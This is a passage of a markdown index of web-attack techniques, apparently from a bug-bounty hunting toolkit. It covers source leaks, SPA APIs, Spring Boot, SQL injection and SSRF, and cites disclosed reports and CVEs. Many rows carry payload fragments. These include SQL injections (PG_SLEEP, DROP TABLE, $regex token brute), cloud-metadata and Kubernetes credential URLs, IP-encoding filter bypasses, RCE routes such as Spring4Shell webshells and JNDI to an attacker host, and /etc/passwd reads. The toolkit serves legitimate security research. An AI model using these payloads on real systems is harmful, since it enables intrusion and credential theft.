| OpenSSH debug banner | <5.7 debug messages leak authorized_keys options | hunt-source-leak.md → Disclosed Report Citations → Version / banner / infra disclosure | CVE-2012-0814, H1 #24984, #141174, #223421 |
| PDF-export internal IP | HTML-template PDF export iframe error pages; internal proxy + Squid version | hunt-source-leak.md → Disclosed Report Citations → Version / banner / infra disclosure | H1 #782979 |
| Jira version info chain | /rest/api/2/user/picker + META-INF/pom.xml unauth disclosure | hunt-source-leak.md → Disclosed Report Citations → Version / banner / infra disclosure | CVE-2019-3403, CVE-2019-8442 |
| Jira QueryComponent field leak | /secure/QueryComponent!Default.jspa; custom field + SLA names | hunt-source-leak.md → Disclosed Report Citations → Version / banner / infra disclosure | CVE-2020-14179, H1 #1003980, #1336397 |
| Tendermint RPC self-doc | net_info/status/consensus_state/validators; node ports + peer IPs | hunt-source-leak.md → Disclosed Report Citations → Version / banner / infra disclosure | H1 #1195423, #1197035 |
| s3cmd-attrs uname leak | x-amz-meta-s3cmd-attrs; uploading system uname/gname | hunt-source-leak.md → Disclosed Report Citations → Version / banner / infra disclosure | H1 #262649, #667032 |
| Hostname-gated admin by IP | bare IP request bypasses hostname ACL; admin/version/listing 403 via hostname | hunt-source-leak.md → Bypass Techniques | H1 #145603 |
| Timing side-channel enumeration | JSON search endpoint; Resource Timing infers record counts + login state | hunt-source-leak.md → Disclosed Report Citations → Version / banner / infra disclosure | H1 #350432 |
| wp-content/debug.log public | WP_DEBUG_LOG left on; path + plugin layout served | hunt-source-leak.md → Common Root Causes | H1 #62778, #1767439, #2778441, #696360 |
| .svn/entries leak | /.svn/entries → file:/// server repo URL + last-author | hunt-source-leak.md → Common Root Causes | H1 #83801 |
| vendor/composer/installed.json | installed.json exposes dependency tree + exact versions + author emails | hunt-source-leak.md → Disclosed Report Citations → Debug-log / metadata files | H1 #1211061 |
| Go pprof unauth | /debug/pprof goroutine/heap/trace; internal file paths | hunt-source-leak.md → Common Root Causes | H1 #1643962 |
| Jenkins logText dump | /job/<name>/lastFailedBuild/logText/progressiveText; EnvInject PATH dump | hunt-source-leak.md → Common Root Causes | H1 #222096 |
| Dir listing index | inurl:"index of" site:<target>; directory indexes + traversal XSS surface | hunt-source-leak.md → Disclosed Report Citations → Generic path-in-error / 403 leaks | H1 #273377 |
| LFI → config/secret chain | LFI reads .git/config, .env, build.sbt; secret_key_base/APP_KEY forgery | hunt-source-leak.md → Related Skills & Chains | H1 #3181066, #2334455 |
| WAF array-param bypass | array in multipart field or JSON body key "param":[] | hunt-source-leak.md → Bypass Techniques | - |
| Source-map old-hash probe | /static/js/main.<old-hash>.js.map, /rev-manifest.json, wayback prior hashes | hunt-source-leak.md → Bypass Techniques | - |
| Path-extension authz bypass | trailing ; / %3b / / / ..; on env-dump 401 | hunt-source-leak.md → Bypass Techniques | H1 #1106009 |
| Google-cache post-patch PII | dork page + open cache: in fresh tab after live fix | hunt-source-leak.md → Bypass Techniques | H1 #1074136 |

## SPA API

| Technique | Applies-when | Hunt file → section | IDs |
|---|---|---|---|
| Bundle config-object key harvest | SPA bundle configure({apiKey, clientId, scopes}) | hunt-spa-api.md → Crown Jewel Targets | H1 #1051029 |
| Bundle service key in public asset | real (non-Maps) service key in publicly-served .js | hunt-spa-api.md → Crown Jewel Targets | H1 #2923061 |
| Minified route-string harvest | minifier stores routes as "resource/action" strings not full URLs | hunt-spa-api.md → Payload & Detection Patterns | - |
| Unauthenticated route family | bundle route family returns 200/400 no Authorization vs gated control | hunt-spa-api.md → Step-by-Step Hunting Methodology | H1 #1627980 |
| 400 business-validation = auth bypass | "field X is mandatory" with no auth; route reached business logic | hunt-spa-api.md → Step-by-Step Hunting Methodology | - |
| Client-supplied privilege flag | mandatory is_admin/role_id/account_type in request body | hunt-spa-api.md → Common Root Causes | H1 #1566325 |
| Bundle-embedded internal host | .azurewebsites.net/*-api.* only in bundle, never in UI | hunt-spa-api.md → Attack Surface Signals | H1 #1627980 |
| Staging/beta API weaker auth | dev-/beta-/staging- host from bundle has weaker auth | hunt-spa-api.md → Bypass Techniques | - |
| API-key scope pivot | key restricted to one service still works on sibling API twin | hunt-spa-api.md → Bypass Techniques | - |
| CORS * on API | Access-Control-Allow-Origin: * on API compounds any gap | hunt-spa-api.md → Attack Surface Signals | - |
| account_id pivot to IDOR | IDs from one endpoint feed other routes; prove router reachable | hunt-spa-api.md → Step-by-Step Hunting Methodology | - |

## Spring Boot

| Technique | Applies-when | Hunt file → section | IDs |
|---|---|---|---|
| Actuator heapdump secret farm | unauth /actuator/heapdump; mine for JWT/creds/tokens | hunt-springboot.md → Crown Jewel Targets | H1 #838635, #862589, #783360, #1662474 |
| Actuator /env property dump | unauth /actuator/env; DB creds AWS keys secrets | hunt-springboot.md → Step-by-Step Hunting Methodology | H1 #1019367, #1022048 |
| Actuator behind gateway prefix | service-xyz/actuator/ path prefix bypass | hunt-springboot.md → Bypass Techniques | H1 #1022048, #783360 |
| /env + /refresh config poisoning | POST SpEL property then /actuator/refresh re-read | hunt-springboot.md → Crown Jewel Targets | - |
| Cloud Function SpEL RCE | spring.cloud.function.routing-expression header | hunt-springboot.md → Payload & Detection Patterns | CVE-2022-22963 |
| Gateway SpEL route filter RCE | POST /actuator/gateway/routes then /gateway/refresh | hunt-springboot.md → Payload & Detection Patterns | CVE-2022-22947 |
| Spring4Shell data binding RCE | class.module.classLoader... AccessLogValve webshell | hunt-springboot.md → Payload & Detection Patterns | CVE-2022-22965 |
| H2 console JNDI RCE | /h2-console; jdbc URL ldap:// attacker | hunt-springboot.md → Step-by-Step Hunting Methodology | CVE-2021-42392 |
| H2 JDBC-URL pure-HTTP RCE | CREATE ALIAS SHELLEX no LDAP needed | hunt-springboot.md → Payload & Detection Patterns | CVE-2022-23221 |
| Jolokia jvmtiAgentLoad RCE | /actuator/jolokia/exec DiagnosticCommand | hunt-springboot.md → Step-by-Step Hunting Methodology | H1 #1547877 |
| Jolokia compilerDirectivesAdd LFI | /!/etc!/hostname path via DiagnosticCommand | hunt-springboot.md → Step-by-Step Hunting Methodology | H1 #1641661 |
| Jolokia reflected XSS | jolokia response reflection | hunt-springboot.md → Disclosed Report Citations | CVE-2018-1000129, H1 #1714563 |
| Spring Boot Admin default creds | /actuator/admin dashboard admin/admin | hunt-springboot.md → Real Impact Examples | H1 #1417635 |
| Spring Security matcher authz bypass | RegexRequestMatcher "." or mvc "**" disagreement | hunt-springboot.md → Common Root Causes | CVE-2022-22978, CVE-2023-20860 |
| X509ProcessingFilter session hijack | client-cert session context flaw | hunt-springboot.md → Disclosed Report Citations | H1 #241244 |
| Actuator logview traversal | /actuator/logfile path traversal | hunt-springboot.md → Disclosed Report Citations | CVE-2021-21234 |
| UriComponentsBuilder redirect SSRF | open redirect via UriComponentsBuilder | hunt-springboot.md → Related Skills & Chains | CVE-2024-22243 |
| BCrypt 72-char truncation | password >72 chars silently truncated | hunt-springboot.md → Disclosed Report Citations | CVE-2025-22228 |
| Heapdump env configprops secret | /actuator/configprops or /actuator/beans | hunt-springboot.md → Step-by-Step Hunting Methodology | H1 #2615168 |
| Whitelabel + X-Application-Context fingerprint | Whitelabel page + X-Application-Context header | hunt-springboot.md → Attack Surface Signals | - |

## SQLi

| Technique | Applies-when | Hunt file → section | IDs |
|---|---|---|---|
| PDO emulated-prepare lexer misparse | PDO emulates prepares; `?%00` NUL in backtick flips a bind placeholder | hunt-sqli.md → PDO Emulated-Prepare Parser Misparse (Searchlight / DUCTF 'legendary') | - |
| mysqljs Object-coercion auth bypass | Express `password[password]=1` → mysqljs escape() backtick identifier | hunt-sqli.md → Payload & Detection Patterns | H1 #506644, #506654, #508346 |
| ORM Leak filter on sensitive field | user controls filter field/operator; `?q=password=~$2y$` | hunt-sqli.md → ORM Leak — Filter on Sensitive Fields (elttam) | CVE-2025-30086, CVE-2025-64748 |
| ORM Leak relational pivot | Django/Beego `created_by__user__password__contains` | hunt-sqli.md → ORM Leak — Filter on Sensitive Fields (elttam) | CVE-2025-30086 |
| Beego parseExprs bypass | `email__password__startswith` ≡ `password__startswith` | hunt-sqli.md → ORM Leak — Filter on Sensitive Fields (elttam) | CVE-2025-30086 |
| Prisma reset-token object injection | JSON body `{"resetToken":{"not":"E"}}` | hunt-sqli.md → ORM Leak — Filter on Sensitive Fields (elttam) | - |
| OData $expand EDM leak | `GET /$metadata` then `?$expand=CreatedBy` leaks User.Password | hunt-sqli.md → ORM Leak — Filter on Sensitive Fields (elttam) | CVE-2025-64748 |
| Ransack default-allow filter | Rails Ransack all model attributes filterable | hunt-sqli.md → ORM Leak — Filter on Sensitive Fields (elttam) | - |
| ClickHouse postgresql() escaping | ClickHouse MySQL-style `\'` vs Postgres standard_conforming_strings | hunt-sqli.md → Cross-Engine Table-Function SQLi — Wrong Escaping Dialect (ClickHouse → PostgreSQL) | CVE-2024-9710, CVE-2025-1522, CVE-2025-1521, ZDI-25-099 |
| Cross-engine COPY FROM PROGRAM | `;END;` transaction breakout + dollar-quoting | hunt-sqli.md → Cross-Engine Table-Function SQLi — Wrong Escaping Dialect (ClickHouse → PostgreSQL) | CVE-2024-9710, CVE-2025-1522, CVE-2025-1521, ZDI-25-099 |
| Rocket.Chat pre-auth NoSQLi | `getPasswordPolicy` token `{"$regex":"^a"}` | hunt-sqli.md → Disclosed Report Citations | CVE-2021-22911, H1 #1130721 |
| Mongoose populate $where | `populate({match})` with `$where:"sleep(5000) \|\| true"` | hunt-sqli.md → Disclosed Report Citations | CVE-2024-53900, CVE-2025-23061 |
| Django values() JSONField SQLi | `Item.objects.values('data__"); DROP TABLE x;--')` | hunt-sqli.md → Disclosed Report Citations | CVE-2024-42005, H1 #2646493 |
| Mozilla blind SQLi OIDC | invite_code `xxx');(SELECT 4564 FROM PG_SLEEP(5))--` | hunt-sqli.md → Disclosed Report Citations | H1 #2209130 |
| Starbucks accounting DB exfil | legacy intranet endpoint; over-privileged DBA read | hunt-sqli.md → Disclosed Report Citations | H1 #531051 |
| Valve countryFilter[] IN injection | PHP array param spliced raw into IN (...) | hunt-sqli.md → Disclosed Report Citations | H1 #383127 |
| GSA User-Agent time SQLi | UA header logged into DB query | hunt-sqli.md → Disclosed Report Citations | H1 #297478 |
| Razer signature-gate SQLi | TransID injected; signature checked inputs not query | hunt-sqli.md → Disclosed Report Citations | H1 #894325 |
| QIWI stacked-query RCE | TScenObject ScenObjects param; ERP + DBA | hunt-sqli.md → Disclosed Report Citations | H1 #816254 |
| HackerOne GraphQL resolver SQLi | `embedded_submission_form_uuid` query-string arg | hunt-sqli.md → Disclosed Report Citations | H1 #435066 |
| Uber base64 JSON SQLi | `p=` param `base64({"user_id":"5755 and sleep(12)=1"})` | hunt-sqli.md → Disclosed Report Citations | H1 #150156 |
| GitLab MilestonesFinder reorder | `?order=(CASE SUBSTR...)` row-ordering oracle | hunt-sqli.md → Disclosed Report Citations | H1 #298176 |
| EXPLAIN ANALYZE → YAML RCE | `SELECT 1; ROLLBACK; INSERT ... !ruby/object` transaction escape | hunt-sqli.md → Disclosed Report Citations | H1 #1663299 |
| Liberapay pickle RCE | UPDATE notifications with pickle blob | hunt-sqli.md → Disclosed Report Citations | H1 #361341 |
| AWS WAF grammar bypass | `alice' \|\| '1' ; && 1<=>0 && 1-1 && 1<=>1 && 1#` | hunt-sqli.md → Disclosed Report Citations | H1 #3591725 |
| Nextcloud ContentProvider SQLi | `--projection "* FROM ocshares;--"` | hunt-sqli.md → Disclosed Report Citations | H1 #291764, #518669 |
| Rocket.Chat users.list $where | `query={"$where":"this.roles.includes('admin')..."}` | hunt-sqli.md → Disclosed Report Citations | H1 #1130874 |
| Oracle APEX bind injection | `/pls/apex/f?);OWA_UTIL.CELLSPRINT(:1);--` | hunt-sqli.md → Payload & Detection Patterns | H1 #178057, #178632 |
| Khan MODx 404 logger INSERT | unsanitized URL path in logging INSERT | hunt-sqli.md → Disclosed Report Citations | H1 #31023 |
| US Navy HSQLDB blind | `sqlmap --dbms=HSQLDB --level=5 --risk=3` | hunt-sqli.md → Disclosed Report Citations | H1 #197755 |
| US DoD pg_sleep ASP | `t=pg_sleep(__30__)--` classic ASP over Postgres | hunt-sqli.md → Disclosed Report Citations | H1 #242882 |
| MSSQL xp_dirtree OOB exfil | `exec master.dbo.xp_dirtree @q` UNC-path beacon | hunt-sqli.md → Disclosed Report Citations | H1 #272506 |
| ArcGIS MapServer where SQLi | `query?where=1=1...` full dataset; unauth GIS REST | hunt-sqli.md → Disclosed Report Citations | H1 #2433970 |
| Rocket.Chat livechat token chain | `loginByToken` `{"$regex":"^..."}` → `loadHistory` | hunt-sqli.md → Disclosed Report Citations | H1 #2580062 |
| Khan CSV export boolean oracle | `videos/en' or'1'=='1_youtube_stats.csv` | hunt-sqli.md → Disclosed Report Citations | H1 #319279 |
| uzbey bare path sleep | `GET /tiles1600/693/sleep(10)` zero-quote/comment | hunt-sqli.md → Disclosed Report Citations | H1 #17225, #17227 |
| DWR typed-param Oracle | `c0-param0=string:1` cartesian heavy-query oracle | hunt-sqli.md → Disclosed Report Citations | H1 #214798 |
| DoD error-to-source reconstruction | `crs_id=%0a` vs `0` pair reconstructs SELECT | hunt-sqli.md → Disclosed Report Citations | H1 #227102 |
| ASP charset-limited != bypass | `usr='/**/or/**/lastName!='` + column-validity oracle | hunt-sqli.md → Disclosed Report Citations | H1 #982202 |
| ImpressCMS installer backtick | `Database name` = `` `vuln` ``; addslashes misses backtick | hunt-sqli.md → Disclosed Report Citations | H1 #983710 |
| Gratipay path quote-parity | `/on/twitter/'` 500 vs `"` 404 pre-scan | hunt-sqli.md → Disclosed Report Citations | H1 #81701 |
| REST upsert row planting | PUT/upsert body boolean injection seeds rows | hunt-sqli.md → Disclosed Report Citations | H1 #1044716 |
| Formidable Pro shortcode SQLi | `frm_forms_preview&after_html=...order_by=...` | hunt-sqli.md → Disclosed Report Citations | H1 #273946 |
| Django HasKey lhs SQLi | `HasKey(lhs=user_input)` Oracle injection | hunt-sqli.md → Disclosed Report Citations | CVE-2024-53908, H1 #2882887 |
| JS ORM SELECT-column splice | `model.getAll(["ckey","cvalue from test..."])` | hunt-sqli.md → Disclosed Report Citations | H1 #506644, #506654, #508346 |
| Harbor Beego q= three patches | `?q=email=~elttam.com` + parseExprs overwrite | hunt-sqli.md → Disclosed Report Citations | CVE-2025-30086 |
| Directus token tfa_secret search | object search term matching secret columns | hunt-sqli.md → Disclosed Report Citations | CVE-2025-64748 |
| Strapi filter WHERE insertion | condition referencing non-existent model field | hunt-sqli.md → Disclosed Report Citations | CVE-2023-34235 |
| Label Studio apply_filter key | `Q(**{key: int(...)})` attacker-controlled key | hunt-sqli.md → Disclosed Report Citations | CVE-2023-47117 |
| Header/cookie injection SQLi | User-Agent/Referer/X-Forwarded-For into DB | hunt-sqli.md → Payload & Detection Patterns | H1 #297478, #868436 |
| ORM _connector injection | `{"_connector": ") OR 1=1 OR ("}` Django Q | hunt-sqli.md → Payload & Detection Patterns | - |
| TypeORM function param | `{name: () => "-1 or firstName=0x..."}` unescaped | hunt-sqli.md → Payload & Detection Patterns | H1 #506654 |
| Drupal PDO placeholder | `array(':name'=>array('test) -- '=>'user1'))` | hunt-sqli.md → Payload & Detection Patterns | CVE-2014-3704 |
| MongoDB $regex token brute | `{"token":{"$regex":"^A"}}` char-by-char | hunt-sqli.md → Payload & Detection Patterns | CVE-2021-22911 |
| MySQL grammar WAF bypass | `||`/`&&`/`<=>`/`1-1`/`IFNULL` mutations | hunt-sqli.md → Bypass Techniques | H1 #3591725 |
| Oracle APEX quote-parity detect | `f?1'=1` 500 vs `f?1''=1` 404 | hunt-sqli.md → Payload & Detection Patterns | H1 #178057 |

## SSRF Cloud

| Technique | Applies-when | Hunt file → section | IDs |
|---|---|---|---|
| Webhook 303 redirect to IMDS | attacker webhook 303 → 169.254.169.254/latest/meta-data | hunt-ssrf-cloud.md → Step-by-Step Hunting Methodology | H1 #508459 |
| PDF-export iframe IMDS | PDF renderer fetches iframe URL; keys in generated PDF | hunt-ssrf-cloud.md → Step-by-Step Hunting Methodology | H1 #2262382 |
| GCP v1beta1 headerless metadata | storefront screenshot; SA token + kube-env Kubelet key | hunt-ssrf-cloud.md → Step-by-Step Hunting Methodology | H1 #341876 |
| IPv4-mapped-IPv6 IMDS bypass | `http://[::ffff:a9fe:a9fe]/` evades literal-IP denylist | hunt-ssrf-cloud.md → Bypass Techniques | H1 #2301565 |
| DNS rebinding IMDS | 1u.ms rebinding defeats one-shot IP validators | hunt-ssrf-cloud.md → Bypass Techniques | CVE-2021-22969, H1 #1369312, #3176157, #2115212 |
| IMDSv1 unauth credential | `http://169.254.169.254/latest/meta-data/iam/security-credentials/` | hunt-ssrf-cloud.md → Step-by-Step Hunting Methodology | H1 #1624140, #1623685, #395521, #1108418 |
| IMDSv2 token gate bypass | PUT /latest/api/token then GET with X-aws-ec2-metadata-token | hunt-ssrf-cloud.md → Step-by-Step Hunting Methodology | - |
| ECS task role credentials | `169.254.170.2$AWS_CONTAINER_CREDENTIALS_RELATIVE_URI` | hunt-ssrf-cloud.md → Step-by-Step Hunting Methodology | H1 #978823 |
| K8s SA token exfil | `kubernetes.default.svc/api/v1/` or `file:///var/run/secrets/.../token` | hunt-ssrf-cloud.md → Step-by-Step Hunting Methodology | H1 #776017, #941178 |
| Azure IMDS metadata | `/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/` | hunt-ssrf-cloud.md → Step-by-Step Hunting Methodology | - |
| GCP metadata OAuth token | `/computeMetadata/v1/instance/service-accounts/default/token` | hunt-ssrf-cloud.md → Step-by-Step Hunting Methodology | H1 #530974, #549882 |
| Hex/decimal IMDS bypass | `0xA9FEA9FE` or `2852039166` decimal | hunt-ssrf-cloud.md → Step-by-Step Hunting Methodology | H1 #2301565 |
| Evernote full-read metadata | www.evernote.com leak AWS metadata + LFI | hunt-ssrf-cloud.md → Disclosed Report Citations | H1 #1189367 |
| Dynatrace custom-integration webhook | console.helium.com / dynatrace webhook discloses AWS metadata | hunt-ssrf-cloud.md → Disclosed Report Citations | H1 #643278, #1055823 |
| Sony crossdomain.php url | crossdomain.php `url` param SSRF to metadata | hunt-ssrf-cloud.md → Disclosed Report Citations | H1 #971590 |
| Phabricator OpenStack metadata | access to metadata server on EC2 and OpenStack | hunt-ssrf-cloud.md → Disclosed Report Citations | H1 #53088 |
| Nextcloud DNS pin bypass | DNS pin middleware tricked into rebinding | hunt-ssrf-cloud.md → Disclosed Report Citations | H1 #2115212 |
| Smokescreen denylist trailing-dot | trailing dot bypasses domain deny_list | hunt-ssrf-cloud.md → Disclosed Report Citations | H1 #1410214 |
| Burp MCP send_http1_request SSRF | Burp MCP server DNS rebinding via tool | hunt-ssrf-cloud.md → Disclosed Report Citations | H1 #3176157 |
| Turbonomic SSRF + secret key | endpoint SSRF and secret key disclosure | hunt-ssrf-cloud.md → Disclosed Report Citations | H1 #2697592 |
| Citrix ADC IMDS chain | CVE-2019-19781 path traversal chains to AWS IMDS | hunt-ssrf-cloud.md → Disclosed Report Citations | CVE-2019-19781 |
| WebLogic SSRF IMDS chain | console unauth SSRF chains to 169.254.169.254 | hunt-ssrf-cloud.md → Disclosed Report Citations | CVE-2020-14882 |
| mod_proxy SSRF | crafted request-uri-path to arbitrary origin | hunt-ssrf-cloud.md → Disclosed Report Citations | CVE-2021-40438 |
| IMDSv1 left enabled | instances default/remain on v1; two-step v2 unnecessary | hunt-ssrf-cloud.md → Common Root Causes | - |
| Headless-browser SSRF engine | PDF/screenshot renderers run browser server-side | hunt-ssrf-cloud.md → Common Root Causes | H1 #2262382, #530974 |
| GCP metadata concealment proxy | platform-level proxy after Shopify root chain | hunt-ssrf-cloud.md → Common Root Causes | H1 #341876 |

## SSRF

| Technique | Applies-when | Hunt file → section | IDs |
|---|---|---|---|
| OOB-Or-It-Didn't-Happen gate | any blind SSRF claim; echo/delay ≠ confirmation | hunt-ssrf.md → OOB-Or-It-Didn't-Happen Gate (Read First) | - |
| Collaborator payload preflight | before dispatch; operator generates GUI payload; one base domain per finding | hunt-ssrf.md → OOB-Or-It-Didn't-Happen Gate (Read First) | - |
| URL-pattern attack-surface map | recon for preview/fetch/import/webhook/proxy/render endpoints + URL-ish params | hunt-ssrf.md → Attack Surface Signals | - |
| Semantic-masking URL param | harmless-named param (`?players=`, `?q=`) passed to client fetch | hunt-ssrf.md → Attack Surface Signals | H1 #3165242, #358119 |
| Host:port config-field sinks | settings dial out on submit; set sslMode none for non-TLS ports | hunt-ssrf.md → Attack Surface Signals | H1 #1018568, #1736390, #1741525, #1746582 |
| Diagram/media/document renderers | PlantUML !include, mermaid, ffmpeg m3u8, video→GIF, PDF, image ML | hunt-ssrf.md → Attack Surface Signals | H1 #689245, #247680, #265050, #409701, #206894 |
| Localhost developer-tooling SSRF | MCP/dev servers, headless-Chrome :9222, SQLite-engine agents | hunt-ssrf.md → Attack Surface Signals | H1 #3176157, #781295 |
| Web Push endpoint registration | arbitrary endpoint URL; server POSTs blindly | hunt-ssrf.md → Attack Surface Signals | H1 #3608558, #411865 |
| HTTP/2 CONNECT forward-proxy tunnel | Envoy allow_connect, Apache AllowCONNECT, HEADERS-only port scan | hunt-ssrf.md → Attack Surface Signals | fl0mb, H1 #310036 |
| K8s manifest URL fields | StorageClass resturl, ValidatingWebhookConfiguration.clientConfig.url | hunt-ssrf.md → Attack Surface Signals | H1 #776017, #941178 |
| Referer-header SSRF | analytics/log pipelines fetch Referer server-side | hunt-ssrf.md → Step-by-Step Hunting Methodology | - |
| Collaborator-as-email-domain SSRF | avatar/link-verify fetches from user email domain | hunt-ssrf.md → Step-by-Step Hunting Methodology | - |
| OpenStack metadata rotation | 169.254.169.254/meta-data/; often missed in rotation | hunt-ssrf.md → Step-by-Step Hunting Methodology | H1 #128685 |
| kubernetes.default.svc probe | HTTPS-only internal DNS when GCP HTTP metadata unreachable | hunt-ssrf.md → Step-by-Step Hunting Methodology | H1 #1115139 |
| Re-run past one-time guard | one-time-per-invocation defenses fail on 2nd job run | hunt-ssrf.md → Step-by-Step Hunting Methodology | H1 #369451 |
| AWS/GCP/Azure/ECS metadata targets | IMDSv1, GCP token, Azure instance, ECS 169.254.170.2 | hunt-ssrf.md → Payload & Detection Patterns | H1 #341876, #530974, #978823 |
| OpenStack/DO/Oracle/Alibaba metadata | often-missed providers in rotation | hunt-ssrf.md → Payload & Detection Patterns | H1 #128685 |
| Internal K8s port targets | kubelet :10250, etcd :2379, apiserver :6443 | hunt-ssrf.md → Payload & Detection Patterns | H1 #776017, #941178 |
| ffmpeg m3u8 blind SSRF | media upload processed by ffmpeg; no URL param needed | hunt-ssrf.md → Payload & Detection Patterns | H1 #115857, #115978 |
| ffmpeg concat/subfile LFI | concat:http://...|file:///etc/passwd; blind existence oracle | hunt-ssrf.md → Payload & Detection Patterns | H1 #115857, #115978, #237381 |
| SVG paint-server/xlink:href SSRF | rasterizer fetches fill=url()/xlink:href; .png + svg Content-Type | hunt-ssrf.md → Payload & Detection Patterns | H1 #265050, #409701, #223203 |
| PlantUML !include SSRF | diagram renderer fetches include URL | hunt-ssrf.md → Payload & Detection Patterns | H1 #689245 |
| Scheme-change redirect SSRF | Location gopher://ftp://git:// past http-only filter | hunt-ssrf.md → Payload & Detection Patterns | H1 #228377, #115748 |
| Auth-smuggling redirect | Location http://user:pass@internal → Authorization: Basic | hunt-ssrf.md → Payload & Detection Patterns | H1 #187520, #204513 |
| Redirect-loop status-code sweep | incrementing 3xx forces >5-redirect error dump of final 200 | hunt-ssrf.md → Payload & Detection Patterns | Searchlight/Assetnote |
| Headless-browser JS exfil | fetch/window.location to metadata; DNS-encoded response | hunt-ssrf.md → Payload & Detection Patterns | H1 #341876, #1115139 |
| Port-scan oracle catalog | error-string/status/length/timing/cURL-code/fault-code differentials | hunt-ssrf.md → Payload & Detection Patterns | H1 #243865, #50537, #406387, #158016 |
| gopher→Redis / git:// CRLF RCE | protocol smuggling to Redis; cron/queue poison | hunt-ssrf.md → Payload & Detection Patterns | H1 #441090 |
| tftp/ftp TARPIT DoS | UDP packet injection; ftp:// resource exhaustion | hunt-ssrf.md → Payload & Detection Patterns | H1 #115748 |
| ipfs:// scheme-handler traversal | %2F-encoded CID path traversal → gateway admin API | hunt-ssrf.md → Payload & Detection Patterns | H1 #3366484 |
| Host-header userinfo@ SSRF | forward proxy splits userinfo@host in Host | hunt-ssrf.md → Payload & Detection Patterns | H1 #310036 |
| HTTP/2 CONNECT stream oracle | :status 200 open vs 503+RST_STREAM closed; one connection | hunt-ssrf.md → Payload & Detection Patterns | fl0mb |
| Client-library parser divergence | libcurl Best-Fit/zone-strip/zero-pad, libuv IDNA, undici, whatwg-url | hunt-ssrf.md → Common Root Causes | H1 #2552179, #2814750, #2493548, #2429894, #1663788, #704621 |
| Hostname-only validation | blocklist hostname never checks resolved IP; dynamic-DNS → private IP | hunt-ssrf.md → Common Root Causes | H1 #3393664 |
| Resolver empty-array vacuous pass | Resolv.getaddresses [] → ips.any? private? passes | hunt-ssrf.md → Common Root Causes | H1 #287245 |
| Filter-range blind spots | PHP FILTER_FLAG_NO_PRIV_RANGE misses metadata.google.internal, 100.100.100.200, 0.0.0.0, 169.254/16 | hunt-ssrf.md → Common Root Causes | H1 #1608039, #925527 |
| Third-party allowlist pivot | trusted domain compromise → Kernel.Open/curl arbitrary fetch | hunt-ssrf.md → Common Root Causes | H1 #1092230 |
| DNS rebinding defense skip on resolution failure | first-lookup error skips defense; CNAME defeats cache pin | hunt-ssrf.md → Common Root Causes | H1 #632101, #369451 |
| Path/extension/allowlist wrong-component check | URL-decoded path, query-stuffed allowlist, multi-@, %0A, # fragment | hunt-ssrf.md → Common Root Causes | H1 #878779, #398641, #643622, #514224 |
| Config/flag injection SSRF | git -c http.<url>.proxy, Solr masterUrl, ShopifyAPI port:@host | hunt-ssrf.md → Common Root Causes | H1 #855276, #1183472, #423437 |
| Windows UNC NTLM leak | Apache on Windows \\host\share → NTLM hash to attacker | hunt-ssrf.md → Common Root Causes | H1 #2585385, #2612028 |
| Forward-proxy CONNECT unrestricted | Envoy/Apache/Squid CONNECT to RFC1918/localhost/metadata | hunt-ssrf.md → Common Root Causes | H1 #310036 |
| Success-path suppression, error-path reflection | 200 swallowed by parser, 500 dumps full body; redirect loop forces it | hunt-ssrf.md → Common Root Causes | Searchlight/Assetnote |
| IPv6 / IPv4-mapped blocklist bypass | [::1], [::ffff:127.0.0.1], zone-id strip, NAT64 /48 | hunt-ssrf.md → Bypass Techniques | H1 #61312, #3634400, #2814750, #2493548 |
| Decimal/octal/hex/short IP encoding | 2130706433, 0x7f000001, 0177.0.0.1, 127.1, 0.0.0.0 | hunt-ssrf.md → Bypass Techniques | H1 #128685, #215105, #925527 |
| DNS rebinding / dynamic-DNS | 0-TTL + CNAME; no-ip/servegame.com → private IP no race | hunt-ssrf.md → Bypass Techniques | H1 #632101, #3393664, #925527 |
| URL parser confusion | evil.com@127.0.0.1, #evil.com, backslash-before-@ split | hunt-ssrf.md → Bypass Techniques | H1 #1747596, #704621 |
| Enclosed-alphanumeric / Best-Fit | bubble-text IPs, curl CJK Best-Fit ¹²7.0.0.1 | hunt-ssrf.md → Bypass Techniques | H1 #1702864, #2552179 |
| Allowlist-substring stuffing | stuff allowlist into ?q=, multi-@ userinfo, %0A LF injection | hunt-ssrf.md → Bypass Techniques | H1 #398641, #643622, #514224 |
| Protocol confusion schemes | file://, dict://, gopher://, git://CRLF, ipfs://traversal, tftp, sftp, ldap | hunt-ssrf.md → Bypass Techniques | H1 #441090, #3366484, #115748 |
| Host-header-driven SSRF | Host builds outbound URL; Host userinfo@ for proxy split | hunt-ssrf.md → Bypass Techniques | H1 #398799, #310036 |
| Backend-selection header SSRF | X-AnonResource-Backend / X-BEResource | hunt-ssrf.md → Bypass Techniques | CVE-2021-26855, H1 #1119224 |
| HTTP/1 + HTTP/2 CONNECT bypass | classic CONNECT + multiplexed HEADERS-only scan | hunt-ssrf.md → Bypass Techniques | fl0mb |
| Test-only validation / save-doesn't-validate | webhook test validates, PATCH save + worker fetch unvalidated | hunt-ssrf.md → Bypass Techniques | ZDI-25-097, ZDI-25-096, CVE-2024-9710 |
| Two-stage oEmbed re-fetch | hop-2 discovered href fetched with no validation | hunt-ssrf.md → Bypass Techniques | H1 #793704, #879803 |
| Failure-email absence oracle | app emails on fetch failure; absence = open-port signal | hunt-ssrf.md → Bypass Techniques | H1 #243277 |
| Fetch-into-file full read-back | downloadable output turns blind SSRF into full read | hunt-ssrf.md → Bypass Techniques | H1 #1364797, #1595006 |
| Chrome DevTools :9222 tab dump | headless context queries remote-debugging port | hunt-ssrf.md → Bypass Techniques | H1 #781295, #783392 |
| GitLab Jira Host-header SSRF | outbound URL built from Host header | hunt-ssrf.md → Disclosed Report Citations | H1 #398799 |
| Exchange backend headers | CVE-2021-26855 X-AnonResource-Backend | hunt-ssrf.md → Disclosed Report Citations | H1 #1119224, #1119228 |
| WordPress pingback SSRF | xmlrpc.php pingback.ping unauthenticated blind + DDoS | hunt-ssrf.md → Disclosed Report Citations | H1 #1004847, #1890719, #406387 |
| Jira OAuth consumerUri | IconUriServlet consumerUri → AWS IMDS | hunt-ssrf.md → Disclosed Report Citations | CVE-2017-9506, H1 #326040 |
| Solr masterUrl replication | ReplicationHandler masterUrl fetch | hunt-ssrf.md → Disclosed Report Citations | CVE-2021-27905, H1 #1183472 |
| WebLogic UDDI operator | SearchPublicRegistries.jsp?operator= | hunt-ssrf.md → Disclosed Report Citations | CVE-2014-4241, H1 #300513 |
| Keycloak OIDC request_uri | request_uri SSRF | hunt-ssrf.md → Disclosed Report Citations | CVE-2020-10770, H1 #1379080 |
